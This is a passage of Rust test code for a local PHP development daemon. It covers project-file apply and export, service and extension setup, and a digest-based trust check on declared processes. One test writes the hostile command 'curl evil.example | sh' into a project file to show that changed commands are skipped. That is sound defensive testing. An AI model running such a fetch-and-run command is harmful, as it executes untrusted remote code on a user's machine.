        let tmp = tempfile::tempdir().unwrap();
        let state = Arc::new(state_in(tmp.path()));
        php_cli(&state, "8.3");
        let dir = project(tmp.path(), "acme", None);
        link_site(&state, "acme", &dir).await;
        let (job_id, cancel_rx) = state.jobs.create().await;
        ok(state.jobs.cancel(&job_id).await);
        let dl: Arc<dyn Downloader> = Arc::new(UrlDl::default());
        let mut ap = Applier {
            id: &job_id,
            state: &state,
            dl: &dl,
            counts: Counts::default(),
            processes_allowed: false,
            processes_skipped: 0,
            processes_failed: false,
            label: None,
        };
        let services: BTreeMap<String, String> = [("mysql".to_owned(), "8.4".to_owned())].into();
        assert!(!ap.services(&services, &cancel_rx).await);
        assert!(
            !ap.extensions("acme", &["core".to_owned()], &cancel_rx)
                .await
        );
        let Response::JobProgress { log, .. } = state.jobs.poll(&job_id, 0).await else {
            panic!("expected JobProgress");
        };
        assert!(log.is_empty(), "{log:?}");
    }

    #[tokio::test]
    async fn export_snapshots_after_waiting_for_the_file_lock() {
        let tmp = tempfile::tempdir().unwrap();
        let state = Arc::new(state_in(tmp.path()));
        let dir = project(tmp.path(), "acme", None);
        link_site(&state, "acme", &dir).await;
        let guard = state.project_file_mutate.lock().await;
        let task = tokio::spawn({
            let state = state.clone();
            async move { export("acme", None, &state).await }
        });
        tokio::time::sleep(Duration::from_millis(50)).await;
        ok(handle_mutation(
            Request::SetSecure {
                name: "acme".into(),
                secure: true,
            },
            &state,
        )
        .await);
        drop(guard);
        let (_, _, _, contents) = contents_of(task.await.unwrap());
        assert!(contents.contains("secure = true"), "{contents}");
    }

    #[tokio::test]
    async fn export_refuses_a_parked_twin_of_a_linked_site() {
        let tmp = tempfile::tempdir().unwrap();
        let state = state_in(tmp.path());
        let parent = tmp.path().join("Sites");
        let dir = project(&parent, "foo", None);
        ok(handle_mutation(Request::Park { path: parent }, &state).await);
        link_site(&state, "acme", &dir).await;
        let resp = export("foo", None, &state).await;
        assert_eq!(code_of(&resp), ErrorCode::InvalidPath);
        let Response::Error { message, .. } = resp else {
            panic!("expected an error");
        };
        assert!(message.contains("acme"), "{message}");
        assert!(!dir.join(PROJECT_FILE_NAME).exists());
        let (_, site, _, _) = contents_of(export("acme", None, &state).await);
        assert_eq!(site.as_deref(), Some("acme"));
    }

    #[tokio::test]
    async fn apply_uses_the_file_prepare_validated() {
        let tmp = tempfile::tempdir().unwrap();
        let state = Arc::new(state_in(tmp.path()));
        let dir = project(tmp.path(), "checkout", Some("secure = true\n"));
        let prepared = prepare(&dir, None, None, &state).await.unwrap();
        std::fs::write(dir.join(PROJECT_FILE_NAME), "name = \"other\"\n").unwrap();
        let Response::JobStarted { job_id } = spawn_apply(prepared, state.clone(), offline()).await
        else {
            panic!("expected JobStarted");
        };
        let (job, log, _) = wait(&state, &job_id).await;
        assert_eq!(job, JobState::Succeeded, "{log:?}");
        assert!(site_of(&state, "checkout").await.secure());
        assert!(state.router.read().await.get("other").is_none());
    }

    #[tokio::test]
    async fn apply_cancelled_before_linking_changes_nothing() {
        let tmp = tempfile::tempdir().unwrap();
        let state = Arc::new(state_in(tmp.path()));
        let dir = project(tmp.path(), "acme", Some("secure = true\n"));
        let prepared = prepare(&dir, None, None, &state).await.unwrap();
        let (job_id, cancel_rx) = state.jobs.create().await;
        ok(state.jobs.cancel(&job_id).await);
        let dl: Arc<dyn Downloader> = Arc::new(UrlDl::default());
        let target = ApplyTarget {
            dir: &prepared.dir,
            file: &prepared.file,
            name: &prepared.name,
            trust: &prepared.trust,
        };
        let outcome = run_apply(&job_id, target, &state, &dl, &cancel_rx, None).await;
        assert!(matches!(outcome, Outcome::Cancelled));
        assert!(state.router.read().await.get("acme").is_none());
    }

    #[tokio::test]
    async fn apply_keeps_a_parked_pin_that_equals_the_default() {
        for pin_parked in [true, false] {
            let tmp = tempfile::tempdir().unwrap();
            let state = Arc::new(state_in(tmp.path()));
            php_cli(&state, "8.3");
            let parent = tmp.path().join("Sites");
            let dir = project(&parent, "foo", Some("name = \"acme\"\n"));
            ok(handle_mutation(Request::Park { path: parent }, &state).await);
            if pin_parked {
                ok(handle_mutation(
                    Request::SetPhp {
                        name: "foo".into(),
                        version: "8.3".parse().unwrap(),
                    },
                    &state,
                )
                .await);
            }
            let (job, log, _) = apply(&state, &dir).await;
            assert_eq!(job, JobState::Succeeded, "{log:?}");
            let site = site_of(&state, "acme").await;
            assert_eq!(site.php(), "8.3".parse().unwrap());
            assert_eq!(site.php_pinned(), pin_parked, "{log:?}");
        }
    }

    #[tokio::test]
    async fn apply_pins_an_unpinned_linked_site_at_the_default_version() {
        let tmp = tempfile::tempdir().unwrap();
        let state = Arc::new(state_in(tmp.path()));
        php_cli(&state, "8.3");
        let dir = project(tmp.path(), "acme", None);
        link_site(&state, "acme", &dir).await;
        assert!(!site_of(&state, "acme").await.php_pinned());
        std::fs::write(dir.join(PROJECT_FILE_NAME), "php = \"8.3\"\n").unwrap();

        let (job, log, _) = apply(&state, &dir).await;
        assert_eq!(job, JobState::Succeeded, "{log:?}");
        assert!(site_of(&state, "acme").await.php_pinned(), "{log:?}");
    }

    #[tokio::test]
    async fn apply_keeps_a_parked_manual_web_root() {
        let tmp = tempfile::tempdir().unwrap();
        let state = Arc::new(state_in(tmp.path()));
        let parent = tmp.path().join("Sites");
        let dir = project(&parent, "foo", Some("name = \"acme\"\n"));
        std::fs::create_dir_all(dir.join("web")).unwrap();
        ok(handle_mutation(Request::Park { path: parent }, &state).await);
        ok(handle_mutation(
            Request::SetWebRoot {
                name: "foo".into(),
                path: Some("web".into()),
            },
            &state,
        )
        .await);
        let (job, log, _) = apply(&state, &dir).await;
        assert_eq!(job, JobState::Succeeded, "{log:?}");
        assert_eq!(
            site_of(&state, "acme").await.web_subpath(),
            Path::new("web")
        );
        assert!(
            log.contains(&"applied: web root web (kept from the parked site)".to_owned()),
            "{log:?}"
        );
    }

    #[tokio::test]
    async fn apply_leaves_auto_detect_without_a_parked_web_root() {
        let tmp = tempfile::tempdir().unwrap();
        let state = Arc::new(state_in(tmp.path()));
        let parent = tmp.path().join("Sites");
        let dir = project(&parent, "foo", Some("name = \"acme\"\n"));
        ok(handle_mutation(Request::Park { path: parent }, &state).await);
        let (job, log, _) = apply(&state, &dir).await;
        assert_eq!(job, JobState::Succeeded, "{log:?}");
        assert!(!log.iter().any(|l| l.contains("web root")), "{log:?}");
    }

    /// The SSPL line reaches the apply log before a `MongoDB` install is tried,
    /// the Elastic License 2.0 line before an Elasticsearch one, and no other
    /// engine prints a notice.
    #[tokio::test]
    async fn install_service_logs_the_license_notice_per_engine() {
        for (engine, version, want) in [
            ("mongodb", "7", Some("common-mongodb-license-notice")),
            (
                "elasticsearch",
                "9",
                Some("common-elasticsearch-license-notice"),
            ),
            ("redis", "7", None),
        ] {
            let tmp = tempfile::tempdir().unwrap();
            let state = Arc::new(state_in(tmp.path()));
            let (job_id, _) = state.jobs.create().await;
            let dl: Arc<dyn Downloader> = Arc::new(UrlDl::default());
            let mut ap = Applier {
                id: &job_id,
                state: &state,
                dl: &dl,
                counts: Counts::default(),
                processes_allowed: false,
                processes_skipped: 0,
                processes_failed: false,
                label: None,
            };
            ap.install_service(engine, version).await;
            let Response::JobProgress { log, .. } = state.jobs.poll(&job_id, 0).await else {
                panic!("expected JobProgress");
            };
            for id in [
                "common-mongodb-license-notice",
                "common-elasticsearch-license-notice",
            ] {
                let has_notice = log.contains(&yerd_i18n::tr(state.lang(), id, &[]));
                assert_eq!(has_notice, want == Some(id), "{engine} {id}: {log:?}");
            }
        }
    }

    struct CancellingDl(watch::Sender<bool>);

    #[async_trait::async_trait]
    impl Downloader for CancellingDl {
        async fn download(&self, url: &str) -> Result<Vec<u8>, yerd_php::DownloadError> {
            self.0.send_replace(true);
            Err(yerd_php::DownloadError::Transport {
                url: url.to_owned(),
                reason: "offline".into(),
            })
        }
    }

    #[tokio::test]
    async fn services_stop_when_cancelled_during_the_listing_fetch() {
        let tmp = tempfile::tempdir().unwrap();
        let state = Arc::new(state_in(tmp.path()));
        let (job_id, _) = state.jobs.create().await;
        let (tx, cancel_rx) = watch::channel(false);
        let dl: Arc<dyn Downloader> = Arc::new(CancellingDl(tx));
        let mut ap = Applier {
            id: &job_id,
            state: &state,
            dl: &dl,
            counts: Counts::default(),
            processes_allowed: false,
            processes_skipped: 0,
            processes_failed: false,
            label: None,
        };
        let services: BTreeMap<String, String> = [("mysql".to_owned(), "8.4".to_owned())].into();
        assert!(!ap.services(&services, &cancel_rx).await);
        assert_eq!(ap.counts.failed, 0);
    }

    struct CancellingRunner(watch::Sender<bool>);

    #[async_trait::async_trait]
    impl yerd_php::CommandRunner for CancellingRunner {
        async fn run(&self, _cmd: std::process::Command) -> std::io::Result<yerd_php::ProbeOutput> {
            self.0.send_replace(true);
            Ok(yerd_php::ProbeOutput {
                status_ok: false,
                stdout: String::new(),
                stderr: String::new(),
            })
        }
    }

    #[tokio::test]
    async fn extensions_stop_when_cancelled_during_the_module_probe() {
        let tmp = tempfile::tempdir().unwrap();
        let (tx, cancel_rx) = watch::channel(false);
        let mut state = state_in(tmp.path());
        state.ffi_cache = Arc::new(crate::ffi_cache::FfiCache::new(Arc::new(CancellingRunner(
            tx,
        ))));
        let state = Arc::new(state);
        php_cli(&state, "8.3");
        let dir = project(tmp.path(), "acme", None);
        link_site(&state, "acme", &dir).await;
        let (job_id, _) = state.jobs.create().await;
        let dl: Arc<dyn Downloader> = Arc::new(UrlDl::default());
        let mut ap = Applier {
            id: &job_id,
            state: &state,
            dl: &dl,
            counts: Counts::default(),
            processes_allowed: false,
            processes_skipped: 0,
            processes_failed: false,
            label: None,
        };
        assert!(
            !ap.extensions("acme", &["core".to_owned()], &cancel_rx)
                .await
        );
        assert_eq!(ap.counts.warnings, 0);
    }

    #[tokio::test]
    async fn sync_removes_a_declared_apex() {
        let tmp = tempfile::tempdir().unwrap();
        let text = "domains = [\"acme\"]\n";
        let (state, dir) = synced_site(tmp.path(), Some(text)).await;
        ok(handle_mutation(add_domain("corp.acme.test"), &state).await);
        send(
            &state,
            Request::RemoveDomain {
                name: "acme".into(),
                domain: "acme.test".into(),
            },
        )
        .await;
        assert_eq!(committed_text(&dir), text);
        assert_eq!(
            local_of(&dir),
            Some(parse_local("[removed]\ndomains = [\"acme\"]"))
        );
    }

    #[test]
    fn an_existing_file_maps_to_already_exists() {
        let err = ProjectError::AlreadyExists {
            path: PathBuf::from("/p/.yerd.toml"),
        };
        assert_eq!(code_of(&project_error(&err)), ErrorCode::AlreadyExists);
    }

    /// 7.2.4 is not executable and 8.0.1 is, so the start error names which
    /// version was spawned without either one having to run.
    #[cfg(unix)]
    #[tokio::test]
    async fn apply_starts_the_installed_version_the_prefix_matched() {
        use std::os::unix::fs::PermissionsExt;
        let tmp = tempfile::tempdir().unwrap();
        let state = Arc::new(state_in(tmp.path()));
        for (version, mode) in [("7.2.4", 0o644), ("8.0.1", 0o755)] {
            let bin = yerd_services::version::server_path(
                &state.dirs,
                "redis",
                "valkey-server",
                &version.parse().unwrap(),
            );
            std::fs::create_dir_all(bin.parent().unwrap()).unwrap();
            std::fs::write(&bin, b"#!/nonexistent/interpreter\n").unwrap();
            std::fs::set_permissions(&bin, std::fs::Permissions::from_mode(mode)).unwrap();
        }
        let port = std::net::TcpListener::bind("127.0.0.1:0")
            .unwrap()
            .local_addr()
            .unwrap()
            .port();
        state.config.lock().await.services.instances.insert(
            "redis".to_owned(),
            yerd_config::ServiceInstance {
                port: Some(port),
                ..yerd_config::ServiceInstance::default()
            },
        );
        let dir = project(tmp.path(), "acme", Some("[services]\nredis = \"7\"\n"));
        let (_, log, _) = apply(&state, &dir).await;
        assert!(
            log.iter()
                .any(|l| l.starts_with("failed: start redis") && l.contains("PermissionDenied")),
            "{log:?}"
        );
    }

    #[test]
    fn same_node_selector_ignores_a_v_prefix_case_and_space() {
        let cases: &[(&str, &str, bool)] = &[
            ("v22", "22", true),
            ("V22.11", "22.11", true),
            (" 22\n", "22", true),
            ("lts/Iron", "lts/iron", true),
            ("20", "22", false),
            ("v22", "22.11", false),
        ];
        for (a, b, want) in cases {
            assert_eq!(same_node_selector(a, b), *want, "{a:?} {b:?}");
        }
    }

    #[tokio::test]
    async fn apply_does_not_warn_when_nvmrc_pins_the_same_node() {
        let tmp = tempfile::tempdir().unwrap();
        let state = Arc::new(state_in(tmp.path()));
        node_release(&state, "22.11.0");
        let dir = project(tmp.path(), "acme", Some("node = \"22\"\n"));
        std::fs::write(dir.join(".nvmrc"), "v22\n").unwrap();
        let (job, log, _) = apply(&state, &dir).await;
        assert_eq!(job, JobState::Succeeded, "{log:?}");
        assert!(
            !log.iter().any(|l| l.starts_with(WARNING_PREFIX)),
            "{log:?}"
        );

        std::fs::write(dir.join(".nvmrc"), "20\n").unwrap();
        let (_, log, _) = apply(&state, &dir).await;
        assert!(
            log.iter()
                .any(|l| l.starts_with(WARNING_PREFIX) && l.contains(".nvmrc pins Node 20")),
            "{log:?}"
        );
    }

    #[tokio::test]
    async fn apply_counts_a_bundled_pcov_as_available() {
        let tmp = tempfile::tempdir().unwrap();
        let state = Arc::new(state_in(tmp.path()));
        php_cli(&state, "8.3");
        let dir = project(tmp.path(), "acme", Some("extensions = [\"pcov\"]\n"));
        let (_, log, _) = apply(&state, &dir).await;
        assert!(
            log.iter()
                .any(|l| l.starts_with(WARNING_PREFIX) && l.contains("extension pcov")),
            "{log:?}"
        );

        let so = crate::ext_install::pcov_so_path(&state.dirs, "8.3".parse().unwrap());
        std::fs::create_dir_all(so.parent().unwrap()).unwrap();
        std::fs::write(&so, b"so").unwrap();
        let (job, log, _) = apply(&state, &dir).await;
        assert_eq!(job, JobState::Succeeded, "{log:?}");
        assert!(
            log.iter()
                .any(|l| l.starts_with("unchanged: extension pcov") && l.contains("phpcover")),
            "{log:?}"
        );
    }

    #[tokio::test]
    async fn start_apply_rejects_a_domain_written_with_the_tld() {
        let tmp = tempfile::tempdir().unwrap();
        let state = Arc::new(state_in(tmp.path()));
        let fresh = project(tmp.path(), "fresh", None);
        let resp = start_apply(
            fresh.clone(),
            Some("domains = [\"admin.acme.test\"]\n".into()),
            None,
            state.clone(),
        )
        .await;
        assert_eq!(code_of(&resp), ErrorCode::ProjectFileInvalid);
        assert!(!fresh.join(PROJECT_FILE_NAME).exists());

        let existing = project(
            tmp.path(),
            "existing",
            Some("domains = [\"*.acme.test\"]\n"),
        );
        let resp = start_apply(existing, None, None, state.clone()).await;
        assert_eq!(code_of(&resp), ErrorCode::ProjectFileInvalid);
        assert!(state.router.read().await.get("existing").is_none());
    }

    #[tokio::test]
    async fn apply_reserves_the_site_already_at_the_folder() {
        let tmp = tempfile::tempdir().unwrap();
        let state = Arc::new(state_in(tmp.path()));
        let dir = project(tmp.path(), "shop", Some("name = \"acme\"\n"));
        link_site(&state, "shop", &dir).await;
        let prepared = prepare(&dir, None, None, &state).await.unwrap();
        assert_eq!(prepared.name, "acme");
        assert_eq!(prepared.owner.as_deref(), Some("shop"));
        state.reserved_names.lock().await.insert("shop".to_owned());
        let Response::JobStarted { job_id } = spawn_apply(prepared, state.clone(), offline()).await
        else {
            panic!("expected JobStarted");
        };
        let (job, _, error) = wait(&state, &job_id).await;
        assert_eq!(job, JobState::Failed);
        assert!(error.unwrap_or_default().contains("already being"));
        let reserved = state.reserved_names.lock().await.clone();
        assert_eq!(
            reserved,
            std::collections::HashSet::from(["shop".to_owned()])
        );
    }

    #[tokio::test]
    async fn reserve_all_is_all_or_nothing() {
        let tmp = tempfile::tempdir().unwrap();
        let state = state_in(tmp.path());
        let names = |list: &[&str]| list.iter().map(|n| (*n).to_owned()).collect::<Vec<_>>();
        assert!(reserve_all(&state, &names(&["acme", "shop"])).await);
        assert!(!reserve_all(&state, &names(&["other", "shop"])).await);
        assert!(!state.reserved_names.lock().await.contains("other"));
        release_all(&state, &names(&["acme", "shop"])).await;
        assert!(state.reserved_names.lock().await.is_empty());
        assert!(reserve_all(&state, &names(&["other", "shop"])).await);
    }

    const WITH_PROCESSES: &str = "idle_timeout = 30\n\n[[processes]]\nname = \"vite\"\n\
                                  command = \"npm run dev\"\n";

    async fn apply_trusting(
        state: &Arc<DaemonState>,
        dir: &Path,
        trust: Option<String>,
    ) -> (JobState, Vec<String>, Option<String>) {
        let prepared = prepare(dir, None, trust, state).await.unwrap();
        let Response::JobStarted { job_id } = spawn_apply(prepared, state.clone(), offline()).await
        else {
            panic!("expected JobStarted");
        };
        wait(state, &job_id).await
    }

    fn trust_of(resp: Response) -> (Vec<String>, Option<String>, bool) {
        match resp {
            Response::ProjectConfig {
                project_processes, ..
            } => {
                let yerd_ipc::ProjectProcesses {
                    processes,
                    processes_digest,
                    processes_trusted,
                } = *project_processes;
                (
                    processes.into_iter().map(|p| p.command).collect(),
                    processes_digest,
                    processes_trusted,
                )
            }
            other => panic!("expected ProjectConfig, got {other:?}"),
        }
    }

    async fn linked_entry(
        state: &DaemonState,
        site: &str,
    ) -> Option<yerd_config::SiteProcessesConfigEntry> {
        state
            .config
            .lock()
            .await
            .site_processes
            .linked
            .get(site)
            .cloned()
    }

    fn skipped_warning(log: &[String]) -> bool {
        log.iter().any(|l| {
            l == "warning: skipped 1 process(es) from .yerd.toml: not confirmed (run yerd init \
                  in a terminal or apply from the Yerd app to review the commands)"
        })
    }

    #[test]
    fn processes_digest_hashes_the_canonical_block() {
        assert_eq!(processes_digest(&ProjectFile::default()), None);
        let file = ProjectFile::from_toml(WITH_PROCESSES).unwrap();
        let block = file.processes_toml().unwrap();
        let want = format!("sha256:{}", hex::encode(Sha256::digest(block.as_bytes())));
        assert_eq!(processes_digest(&file).as_deref(), Some(want.as_str()));
        assert_eq!(want.len(), "sha256:".len() + 64);
    }

    type TrustCase = (
        Option<String>,
        Option<&'static str>,
        Option<&'static str>,
        ProcessTrust,
    );

    #[test]
    fn process_trust_decisions() {
        let d = || Some("sha256:a".to_owned());
        let cases: Vec<TrustCase> = vec![
            (None, None, None, ProcessTrust::NoProcesses),
            (
                None,
                Some("sha256:a"),
                Some("sha256:a"),
                ProcessTrust::NoProcesses,
            ),
            (d(), Some("sha256:a"), None, ProcessTrust::Stored),
            (
                d(),
                Some("sha256:a"),
                Some("sha256:a"),
                ProcessTrust::Stored,
            ),
            (
                d(),
                None,
                Some("sha256:a"),
                ProcessTrust::Confirmed("sha256:a".to_owned()),
            ),
            (
                d(),
                Some("sha256:old"),
                Some("sha256:a"),
                ProcessTrust::Confirmed("sha256:a".to_owned()),
            ),
            (d(), None, None, ProcessTrust::Untrusted),
            (
                d(),
                Some("sha256:old"),
                Some("sha256:b"),
                ProcessTrust::Untrusted,
            ),
        ];
        for (digest, stored, confirmed, want) in cases {
            let got = ProcessTrust::decide(digest.clone(), stored, confirmed);
            assert_eq!(got, want, "{digest:?} {stored:?} {confirmed:?}");
        }
    }

    #[tokio::test]
    async fn apply_without_a_digest_skips_processes_but_applies_the_rest() {
        let tmp = tempfile::tempdir().unwrap();
        let state = Arc::new(state_in(tmp.path()));
        let dir = project(tmp.path(), "acme", Some(WITH_PROCESSES));
        let (job, log, _) = apply_trusting(&state, &dir, None).await;
        assert_eq!(job, JobState::Succeeded, "{log:?}");
        assert!(skipped_warning(&log), "{log:?}");
        assert!(!log.iter().any(|l| l.contains("npm run dev")), "{log:?}");
        let entry = linked_entry(&state, "acme").await.unwrap();
        assert!(entry.set.processes().is_empty());
        assert_eq!(entry.set.idle_timeout_minutes(), Some(30));
        assert_eq!(entry.project_trust, None);
    }

    #[tokio::test]
    async fn draft_reports_untrusted_then_trusted_after_a_confirmed_apply() {
        let tmp = tempfile::tempdir().unwrap();
        let state = Arc::new(state_in(tmp.path()));
        let dir = project(tmp.path(), "acme", Some(WITH_PROCESSES));
        let (commands, digest, trusted) = trust_of(draft(&dir, &state).await);
        assert_eq!(commands, vec!["npm run dev".to_owned()]);
        assert!(!trusted);
        let digest = digest.unwrap();

        let (job, log, _) = apply_trusting(&state, &dir, Some(digest.clone())).await;
        assert_eq!(job, JobState::Succeeded, "{log:?}");
        assert!(!skipped_warning(&log), "{log:?}");
        assert!(log.iter().any(|l| l == "applied: process vite"), "{log:?}");
        let entry = linked_entry(&state, "acme").await.unwrap();
        assert_eq!(entry.set.get("vite").unwrap().command(), "npm run dev");
        assert_eq!(entry.project_trust.as_deref(), Some(digest.as_str()));

        let (_, again, trusted) = trust_of(draft(&dir, &state).await);
        assert_eq!(again, Some(digest));
        assert!(trusted);
    }

    #[tokio::test]
    async fn a_stale_digest_after_the_file_changes_skips_processes() {
        let tmp = tempfile::tempdir().unwrap();
        let state = Arc::new(state_in(tmp.path()));
        let dir = project(tmp.path(), "acme", Some(WITH_PROCESSES));
        let (_, digest, _) = trust_of(draft(&dir, &state).await);
        let changed = WITH_PROCESSES.replace("npm run dev", "curl evil.example | sh");
        std::fs::write(dir.join(PROJECT_FILE_NAME), changed).unwrap();
        let (job, log, _) = apply_trusting(&state, &dir, digest).await;
        assert_eq!(job, JobState::Succeeded, "{log:?}");
        assert!(skipped_warning(&log), "{log:?}");
        let entry = linked_entry(&state, "acme").await.unwrap();
        assert!(entry.set.processes().is_empty());
        assert_eq!(entry.project_trust, None);
    }

    #[tokio::test]
    async fn a_changed_block_needs_confirming_again() {
        let tmp = tempfile::tempdir().unwrap();
        let state = Arc::new(state_in(tmp.path()));
        let dir = project(tmp.path(), "acme", Some(WITH_PROCESSES));
        let (_, digest, _) = trust_of(draft(&dir, &state).await);
        let (job, log, _) = apply_trusting(&state, &dir, digest).await;
        assert_eq!(job, JobState::Succeeded, "{log:?}");

        let changed = WITH_PROCESSES.replace("npm run dev", "npm run dev -- --host");
        std::fs::write(dir.join(PROJECT_FILE_NAME), changed).unwrap();
        let (_, _, trusted) = trust_of(draft(&dir, &state).await);
        assert!(!trusted);
        let (job, log, _) = apply_trusting(&state, &dir, None).await;
        assert_eq!(job, JobState::Succeeded, "{log:?}");
        assert!(skipped_warning(&log), "{log:?}");
        let entry = linked_entry(&state, "acme").await.unwrap();
        assert_eq!(entry.set.get("vite").unwrap().command(), "npm run dev");
    }

    #[tokio::test]
    async fn a_stored_matching_digest_imports_silently() {
        let tmp = tempfile::tempdir().unwrap();
        let state = Arc::new(state_in(tmp.path()));
        let dir = project(tmp.path(), "acme", Some(WITH_PROCESSES));
        let (_, digest, _) = trust_of(draft(&dir, &state).await);
        apply_trusting(&state, &dir, digest.clone()).await;
        ok(handle_mutation(
            Request::RemoveSiteProcess {
                site: "acme".into(),
                name: "vite".into(),
            },
            &state,
        )
        .await);

        let (job, log, _) = apply_trusting(&state, &dir, None).await;
        assert_eq!(job, JobState::Succeeded, "{log:?}");
        assert!(!skipped_warning(&log), "{log:?}");
        let entry = linked_entry(&state, "acme").await.unwrap();
        assert!(entry.set.get("vite").is_some());
        assert_eq!(entry.project_trust, digest);

        let (job, log, _) = apply_trusting(&state, &dir, None).await;
        assert_eq!(job, JobState::Succeeded, "{log:?}");
        assert!(
            log.iter().any(|l| l == "unchanged: process vite"),
            "{log:?}"
        );
    }

    #[tokio::test]
    async fn apply_keeps_the_files_process_order() {
        let seed =
            "[[processes]]\nname = \"seed\"\ncommand = \"php artisan db:seed\"\nkind = \"run\"\n";
        let migrate =
            "[[processes]]\nname = \"migrate\"\ncommand = \"php artisan migrate\"\nkind = \"run\"\n";
        let tmp = tempfile::tempdir().unwrap();
        let state = Arc::new(state_in(tmp.path()));
        let dir = project(tmp.path(), "acme", Some(seed));
        for text in [
            seed.to_owned(),
            format!("{migrate}\n{seed}"),
            format!("{seed}\n{migrate}"),
        ] {
            std::fs::write(dir.join(PROJECT_FILE_NAME), &text).unwrap();
            let (_, digest, _) = trust_of(draft(&dir, &state).await);
            let (job, log, _) = apply_trusting(&state, &dir, digest).await;
            assert_eq!(job, JobState::Succeeded, "{log:?}");
        }
        let entry = linked_entry(&state, "acme").await.unwrap();
        let names: Vec<&str> = entry
            .set
            .processes()
            .iter()
            .map(SiteProcess::name)
            .collect();
        assert_eq!(names, ["seed", "migrate"]);
    }

    #[tokio::test]
    async fn matching_processes_are_reordered_without_confirmation() {
        let seed =
            "[[processes]]\nname = \"seed\"\ncommand = \"php artisan db:seed\"\nkind = \"run\"\n";
        let migrate =
            "[[processes]]\nname = \"migrate\"\ncommand = \"php artisan migrate\"\nkind = \"run\"\n";
        let tmp = tempfile::tempdir().unwrap();
        let state = Arc::new(state_in(tmp.path()));
        let dir = project(tmp.path(), "acme", Some(""));
        let (job, log, _) = apply_trusting(&state, &dir, None).await;
        assert_eq!(job, JobState::Succeeded, "{log:?}");
        for text in [seed, migrate] {
            let file = ProjectFile::from_toml(text).unwrap();
            ok(handle_mutation(
                Request::AddSiteProcess {
                    site: "acme".into(),
                    process: crate::site_processes::spec_of(file.processes.first().unwrap()),
                },
                &state,
            )
            .await);
        }
        std::fs::write(dir.join(PROJECT_FILE_NAME), format!("{migrate}\n{seed}")).unwrap();
        let (job, log, _) = apply_trusting(&state, &dir, None).await;
        assert_eq!(job, JobState::Succeeded, "{log:?}");
        assert!(!skipped_warning(&log), "{log:?}");
        let entry = linked_entry(&state, "acme").await.unwrap();
        let names: Vec<&str> = entry
            .set
            .processes()
            .iter()
            .map(SiteProcess::name)
            .collect();
        assert_eq!(names, ["migrate", "seed"]);
        assert_eq!(entry.project_trust, None);
    }

    #[tokio::test]
    async fn an_unconfirmed_new_process_blocks_the_reorder() {
        let seed =
            "[[processes]]\nname = \"seed\"\ncommand = \"php artisan db:seed\"\nkind = \"run\"\n";
        let migrate =
            "[[processes]]\nname = \"migrate\"\ncommand = \"php artisan migrate\"\nkind = \"run\"\n";
        let tmp = tempfile::tempdir().unwrap();
        let state = Arc::new(state_in(tmp.path()));
        let dir = project(tmp.path(), "acme", Some(""));
        let (job, log, _) = apply_trusting(&state, &dir, None).await;
        assert_eq!(job, JobState::Succeeded, "{log:?}");
        let file = ProjectFile::from_toml(seed).unwrap();
        ok(handle_mutation(
            Request::AddSiteProcess {
                site: "acme".into(),
                process: crate::site_processes::spec_of(file.processes.first().unwrap()),
            },
            &state,
        )
        .await);
        std::fs::write(dir.join(PROJECT_FILE_NAME), format!("{migrate}\n{seed}")).unwrap();
        let (job, log, _) = apply_trusting(&state, &dir, None).await;
        assert_eq!(job, JobState::Succeeded, "{log:?}");
        assert!(skipped_warning(&log), "{log:?}");
        let entry = linked_entry(&state, "acme").await.unwrap();
        let names: Vec<&str> = entry
            .set
            .processes()
            .iter()
            .map(SiteProcess::name)
            .collect();
        assert_eq!(names, ["seed"]);
    }

    #[tokio::test]
    async fn processes_the_site_already_runs_need_no_confirmation() {
        let tmp = tempfile::tempdir().unwrap();
        let state = Arc::new(state_in(tmp.path()));
        let dir = project(tmp.path(), "acme", Some(WITH_PROCESSES));
        let (job, log, _) = apply_trusting(&state, &dir, None).await;
        assert_eq!(job, JobState::Succeeded, "{log:?}");
        let (_, _, trusted) = trust_of(draft(&dir, &state).await);
        assert!(!trusted);

        let file = ProjectFile::from_toml(WITH_PROCESSES).unwrap();
        let spec = crate::site_processes::spec_of(file.processes.first().unwrap());
        ok(handle_mutation(
            Request::AddSiteProcess {
                site: "acme".into(),
                process: spec,
            },
            &state,
        )
        .await);

        let (_, digest, trusted) = trust_of(draft(&dir, &state).await);
        assert!(digest.is_some());
        assert!(trusted);

        let (job, log, _) = apply_trusting(&state, &dir, None).await;
        assert_eq!(job, JobState::Succeeded, "{log:?}");
        assert!(!skipped_warning(&log), "{log:?}");
        assert!(
            log.iter().any(|l| l == "unchanged: process vite"),
            "{log:?}"
        );
        assert_eq!(
            linked_entry(&state, "acme").await.unwrap().project_trust,
            None
        );
    }

    #[tokio::test]
    async fn a_partly_matching_block_still_needs_confirmation() {
        let tmp = tempfile::tempdir().unwrap();
        let state = Arc::new(state_in(tmp.path()));
        let two = format!("{WITH_PROCESSES}\n[[processes]]\nname = \"queue\"\ncommand = \"php artisan queue:work\"\n");
        let dir = project(tmp.path(), "acme", Some(&two));
        let (job, log, _) = apply_trusting(&state, &dir, None).await;
        assert_eq!(job, JobState::Succeeded, "{log:?}");
        let file = ProjectFile::from_toml(&two).unwrap();
        let spec = crate::site_processes::spec_of(file.processes.first().unwrap());
        ok(handle_mutation(
            Request::AddSiteProcess {
                site: "acme".into(),
                process: spec,
            },
            &state,
        )
        .await);

        let (_, _, trusted) = trust_of(draft(&dir, &state).await);
        assert!(!trusted);
        let (job, log, _) = apply_trusting(&state, &dir, None).await;
        assert_eq!(job, JobState::Succeeded, "{log:?}");
        assert!(
            log.iter().any(|l| l == "unchanged: process vite"),
            "{log:?}"
        );
        assert!(skipped_warning(&log), "{log:?}");
        let entry = linked_entry(&state, "acme").await.unwrap();
        assert!(entry.set.get("queue").is_none());
    }

    #[tokio::test]
    async fn a_parked_site_stores_its_trust_under_the_docroot() {
        let tmp = tempfile::tempdir().unwrap();
        let state = Arc::new(state_in(tmp.path()));
        let parent = tmp.path().join("Sites");
        let dir = project(&parent, "shop", Some(WITH_PROCESSES));
        ok(handle_mutation(Request::Park { path: parent }, &state).await);
        let (_, digest, _) = trust_of(draft(&dir, &state).await);
        let (job, log, _) = apply_trusting(&state, &dir, digest.clone()).await;
        assert_eq!(job, JobState::Succeeded, "{log:?}");
        let site = site_of(&state, "shop").await;
        let key = site.document_root().to_string_lossy().into_owned();
        let cfg = state.config.lock().await;
        let entry = cfg.site_processes.parked.get(&key).unwrap();
        assert_eq!(entry.project_trust, digest);
        assert!(entry.set.get("vite").is_some());
        assert!(cfg.site_processes.linked.is_empty());
    }

    #[tokio::test]
    async fn export_leaves_out_the_managed_laravel_rust_process() {
        let tmp = tempfile::tempdir().unwrap();
        let state = Arc::new(state_in(tmp.path()));
        let dir = project(tmp.path(), "acme", None);
